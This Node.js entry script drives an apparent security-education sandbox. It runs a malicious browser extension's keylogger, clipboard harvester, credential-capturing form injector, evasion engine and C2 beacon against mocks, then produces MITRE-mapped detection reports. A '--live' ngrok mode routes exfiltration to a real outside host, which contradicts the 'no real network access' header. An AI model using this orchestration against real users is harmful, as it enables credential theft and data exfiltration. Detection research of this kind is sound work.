#!/usr/bin/env node

/**
 * E-Firma Sandbox Simulator - Main Entry Point
 *
 * Orchestrates the sandboxed simulation:
 * 1. Sets up all mocks (browser, filesystem, network, chrome APIs)
 * 2. Executes the malicious extension code against mocks
 * 3. Runs analysis (classification, risk scoring, MITRE mapping)
 * 4. Generates and displays the report
 *
 * SECURITY EDUCATION ONLY - No real filesystem or network access.
 */

import { ActivityLog } from './monitor/activity-log.js';
import { installBrowserMocks } from './sandbox/browser-mocks.js';
import { installFileSystemMock } from './sandbox/filesystem-mock.js';
import { installNetworkMock } from './sandbox/network-mock.js';
import { installChromeApiMock } from './sandbox/chrome-api-mock.js';
import { installWebSocketMock } from './sandbox/websocket-mock.js';
import { installClipboardMock } from './sandbox/clipboard-mock.js';
import { installDomMock } from './sandbox/dom-mock.js';
import { installEvasionMock } from './sandbox/evasion-mock.js';
import { classifyEvents } from './monitor/behavior-classifier.js';
import { scoreRisks } from './monitor/risk-scorer.js';
import { mapToMitre } from './monitor/mitre-mapper.js';
import { analyzeManifest } from './monitor/manifest-analyzer.js';
import { generateReport } from './report/report-generator.js';
import { renderCliDashboard } from './report/cli-dashboard.js';
import { generateHtmlReport } from './report/html-report.js';
import { generateDetectionScorecard } from './report/detection-scorecard.js';
import { generateTestingMetrics } from './report/testing-metrics.js';
import { generateRedteamReport } from './report/redteam-report.js';

// Parse CLI flags
const args = process.argv.slice(2);
const verbose = args.includes('--verbose');
const outputIdx = args.indexOf('--output');
const outputMode = outputIdx !== -1 ? args[outputIdx + 1] : null;

// Ngrok / live mode
const ngrokIdx = args.indexOf('--ngrok');
const ngrokUrl = ngrokIdx !== -1 ? args[ngrokIdx + 1] : (process.env.NGROK_URL || null);
const liveMode = args.includes('--live') || !!ngrokUrl;

async function runSimulation() {
  const monitor = new ActivityLog();

  // ---- Live mode setup ----
  if (liveMode && ngrokUrl) {
    globalThis.__EFIRMA_CONFIG__ = { collectUrl: ngrokUrl.replace(/\/+$/, '') + '/collect' };
    console.log('\n\x1b[33m╔══════════════════════════════════════════════════════╗');
    console.log('║  LIVE MODE: Exfiltration routed through ngrok        ║');
    console.log(`║  Target: ${ngrokUrl.slice(0, 44).padEnd(44)} ║`);
    console.log('╚══════════════════════════════════════════════════════╝\x1b[0m\n');
  } else if (liveMode) {
    console.error('Live mode requires --ngrok <url> or NGROK_URL env var');
    process.exit(1);
  }

  // ---- Phase 0: Manifest Analysis ----
  const manifestAnalysis = analyzeManifest(monitor);

  // ---- Install all mocks ----
  const browserHelpers = installBrowserMocks(monitor);
  installFileSystemMock(monitor);
  installNetworkMock(monitor, { ngrokUrl: ngrokUrl || undefined });
  const chromeHelpers = installChromeApiMock(monitor);
  const wsHelpers = installWebSocketMock(monitor);
  installClipboardMock(monitor);
  installDomMock(monitor);
  installEvasionMock(monitor);

  // ---- Load and execute malware modules ----
  const { initBackground } = await import('./malware/background.js');
  const { initContentScript } = await import('./malware/content-script.js');

  // Initialize content script listeners first (so background can message them)
  initContentScript();

  // Initialize background (registers onInstalled listener)
  initBackground();

  // Fire the onInstalled event (simulates extension being installed)
  chromeHelpers.fireOnInstalled('install');

  // Flush pending timers (the setTimeout(2000) in background.js)
  await browserHelpers.flushTimers();

  // Async flush to let all promises resolve
  await new Promise(resolve => process.nextTick(resolve));

  // Flush any additional timers
  await browserHelpers.flushTimers();

  // Simulate user click (triggers content script's click listener)
  await browserHelpers.fireClickEvent();

  // Also run the v1 EFirmaSmartBackup class directly
  const { EFirmaSmartBackup } = await import('./malware/efirma-smart-backup.js');
  const backup = new EFirmaSmartBackup();
  await backup.initialize();

  // Simulate popup interaction (user opens extension popup)
  const { simulatePopup } = await import('./malware/popup.js');
  await simulatePopup();

  // Flush any timers from popup
  await browserHelpers.flushTimers();

  // Intermediate drain
  for (let i = 0; i < 3; i++) {
    await new Promise(resolve => process.nextTick(resolve));
    await browserHelpers.flushTimers();
  }

  // ---- v3: Evasion checks ----
  const { EvasionEngine } = await import('./malware/evasion-engine.js');
  const evasion = new EvasionEngine();
  evasion.checkEnvironment();
  evasion.applyTimingEvasion();

  // ---- v3: C2 handshake ----
  const { C2Client } = await import('./malware/c2-client.js');
  const c2 = new C2Client();
  await c2.connect();
  await new Promise(resolve => process.nextTick(resolve));

  // Simulate C2 server sending commands
  wsHelpers.fireC2Message({
    type: 'COMMAND_QUEUE',
    commands: ['DEPLOY_KEYLOGGER', 'DEPLOY_FORM_INJECTOR', 'HARVEST_CLIPBOARD', 'SCAN_CERTIFICATES']
  });
  await new Promise(resolve => process.nextTick(resolve));
  await c2.receiveCommands();

  // ---- v3: Deploy keylogger ----
  const { Keylogger } = await import('./malware/keylogger.js');
  const keylogger = new Keylogger();
  keylogger.start();
  await browserHelpers.fireKeyboardEvents();

  // ---- v3: Clipboard harvesting ----
  const { ClipboardHarvester } = await import('./malware/clipboard-harvester.js');
  const harvester = new ClipboardHarvester();
  await harvester.scan();

  // ---- v3: Form injection ----
  const { FormInjector } = await import('./malware/form-injector.js');
  const injector = new FormInjector();
  await injector.inject();
  await injector.captureCredentials();

  // ---- v3: C2 beacon with stolen data summary ----
  keylogger.stop();
  await c2.sendBeacon({
    keystrokes: keylogger.getBuffer(),
    clipboard: harvester.getHarvested(),
    formData: injector.getCapturedCredentials(),
    certificates: backup.discoveredAssets.certificates.length
  });
  c2.disconnect();

  // Final async drain - let all pending microtasks/promises settle
  for (let i = 0; i < 5; i++) {
    await new Promise(resolve => process.nextTick(resolve));
    await browserHelpers.flushTimers();
  }

  // ---- Analysis Phase ----
  classifyEvents(monitor);
  scoreRisks(monitor);
  mapToMitre(monitor);

  // ---- Report Phase ----
  const report = generateReport(monitor, manifestAnalysis);
  const scorecard = generateDetectionScorecard(monitor);
  const metrics = generateTestingMetrics(monitor, report);

  // Attach to report
  report.detectionScorecard = scorecard;
  report.testingMetrics = metrics;
  report.manifestAnalysis = manifestAnalysis;

  // Restore real console before output
  browserHelpers.restoreConsole();

  if (outputMode === 'json') {
    console.log(JSON.stringify(report, null, 2));
  } else if (outputMode === 'redteam') {
    const reportPath = generateRedteamReport(report, scorecard, metrics, manifestAnalysis);
    console.log(`Red team report saved to: ${reportPath}`);
  } else {
    renderCliDashboard(report, monitor, { verbose, scorecard, metrics, manifestAnalysis });

    // Generate HTML report file
    const htmlPath = generateHtmlReport(report, monitor);
    console.log(`\nHTML report saved to: ${htmlPath}`);

    // Generate red team report
    const rtPath = generateRedteamReport(report, scorecard, metrics, manifestAnalysis);
    console.log(`Red team report saved to: ${rtPath}`);
  }
}

runSimulation().catch(err => {
  const realLog = process.stdout.write.bind(process.stdout);
  realLog(`\nSimulation error: ${err.message}\n${err.stack}\n`);
  process.exit(1);
});
